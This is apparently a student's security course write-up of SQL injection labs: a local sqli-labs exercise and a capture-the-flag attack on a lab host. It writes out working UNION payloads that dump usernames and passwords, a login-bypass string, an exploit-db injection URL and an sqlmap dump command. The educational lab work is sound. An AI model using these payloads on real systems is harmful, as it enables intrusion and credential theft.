# Class Activity 9.1 SQLi Review

## Setup

### 1. Enable and Start MySQL
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/01118e61-79ef-472e-bd59-1f3e56130ac1" />

**MySQL was already installed changed to MariaDB so the command `mysql_secure_installation` has changed a bit**
```
sudo mariadb-secure-installation

Hit Enter for root password

Unix Auth: N
Change Root Pass: Y
Enter in new root password: ____
Remove anon users: Y
Disallow root login remotely: Y
Remove test database: Y
Reload privileges: Y
```

### 2. Git clone the repo into a new directory

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/3c35d28e-0104-43d0-8a5d-c6523aba553b" />

### 3. Start a php web shell 

`sudo php -S 127.0.0.1:8090 -t .`  
**Make sure you run with sudo otherwise it will not work!**

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/eebc3e65-575e-450d-85fa-c127127f2c1c" />


### 4. Navigate to the right address and host
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/8e3eff8f-c243-45e6-a37e-d2e591205137" />

### 5. When on the web page navigate to the first link **Setup Database for labs**
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/01933366-e421-434d-a70e-994b14465381" />

### 6. Edit the config file
/SEC335/Week9/sqli-labs/Less-1/index.php

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/30df177a-7a41-4345-83fb-9d015281f973" />


## Deliverables 
### 1.  Display the Login name and password for arbitrary user


`127.0.0.1:8090/Less-1?id=1`


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/e53c2b76-9075-46e7-add4-31a7651e94c7" />


### 2.  Error condition when number of columns are exceeded


`127.0.0.1:8090/Less-1?id=-1' union select 1,2,3--+`


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/c3f0c0f8-445d-4b82-b21d-d22d0297d308" />


`127.0.0.1:8090/Less-1?id=-1' union select 1,2,3,4--+`


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/7a3de22b-5754-4037-86b7-b209afcff33c" />


### 3.  A Union select that displays your own value for login name and password


`127.0.0.1:8090/Less-1?id=-1' union select 1,"john","doe"--+`


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/9873fc41-c5d3-4d68-8b7b-17c4bdea56ce" />


### 4.  Another union that displays the mysql user and database


`127.0.0.1:8090/Less-1?id=-1' union all select 1, user(), database()--+`


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/163f6ae8-c6a9-4b04-b400-86b394be7c9c" />


### 5.  A union that dumps all the tables in the current database


`127.0.0.1:8090/Less-1?id=-1' union all select 1,'sec335',GROUP_CONCAT(Table_name SEPARATOR' ') FROM information_schema.tables--+`


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/d3450b1c-fa81-41be-9465-816f233b8116" />


### 6.  A union that dumps all the usernames and passwords

`127.0.0.1:8090/Less-1?id=-1' union all select 1, 'sec335', GROUP_CONCAT(username,' - ',password SEPARATOR':') FROM users--+`


<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/2f47c83c-68b9-4ae3-bb3a-7ee2e19870a1" />


### 7. Run a SQLmap to dump the content of 127.0.0.1:8090


`sqlmap -u "http://127.0.0.1:8090/Less-1?id=1" -dump`

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/d201f2bb-49ed-430e-8d15-e009f556a4ba" />

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/787a680c-23d4-4457-a958-0a676662127d" />

---

# Lab 9.2 - Exploiting Gloin

**Target:** gloin.shire.org
- We will run a nslookup on the host first

`nslookup gloin.shire.org 10.0.5.22`

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/b22f6ef3-43d3-42a8-abdd-d4de5f8fde56" />

We find the target IP is 10.0.5.31.

## Finding open ports

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/68c0d2d0-f42e-41f4-ab66-c724d3a3ae58" />

**Results:**  
SSH on port 22/tcp  
SSL/HTTP on port 443/tcp  
RDP on port 3389/tcp

## Discovering Vulnerabilities

Navigating to `https://10.0.5.31` brought me to a login page. Using the knowledge I learned from the last lab, we can use SQL injection to help us.

<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/580409a6-00e2-4eff-8826-3949364b0a85" />

## Achieving a foothold
I was able to successfully login by inserting `' OR '1'='1` into the box.  
It logged me in under John D Smith
<img width="auto" height="auto" alt="image" src="https://github.com/user-attachments/assets/404794fe-86b9-43d8-923e-d338fa123ba0" />

## Granting root privileges
After doing some digging I found this website which gave me leverage into granting access. https://www.exploit-db.com/exploits/50398

So after entering this command into the search bar: 

`https://10.0.5.31/entrance_exam/take_exam.php?id=%27+UNION+SELECT+1,username||%27;%27||password,3,4,5,6,7+FROM+admin_list;`

<img width="623" height="162" alt="image" src="https://github.com/user-attachments/assets/b39e5fe2-04a2-42eb-9c23-d9f7df093a43" />

After this part I was a little stuck, until it dawned on me that it was actually a hash value.
<img width="1012" height="545" alt="image" src="https://github.com/user-attachments/assets/5f7b9835-94a8-4118-a0fe-408c0d651d96" />

After cracking the hash I was then able to get the admin credentials.

Earlier I found ssh was one of the ports open on this host, so we ssh into the administrator account with the password we cracked.

<img width="540" height="281" alt="image" src="https://github.com/user-attachments/assets/2dcb0e92-b0f3-4a80-9581-2c73ed34f94b" />

## User Flag
```
cd ..

cd gloin

cat .\user-flag.txt
```
<img width="452" height="557" alt="image" src="https://github.com/user-attachments/assets/0ad788e2-a366-46df-a099-f7910870dbba" />

## Root Flag

<img width="356" height="70" alt="image" src="https://github.com/user-attachments/assets/d24b4e33-03a6-4f32-9648-31229c314aee" />

## How might the vulnerabilities be mitigated by the systems administrator and developer?

First by removing the default administrator account since that's how I initially gained access to this system. Most experienced attackers typically research the target operating system to identify known vulnerabilities. It's important to regularly update credentials whether they have elevated privileges or standard access. Strong and difficult passwords are critical for security. If you're running web applications ensure it's secure. In this case, the application's weak security measures allowed me to exploit SQL injection vulnerabilities and extract sensitive data that should have been protected.

## Reflection
This was not too difficult to attack, it had a lot of possible ways to approach and acquire admin access. It took a lot of researching to find common vulnerabilities within.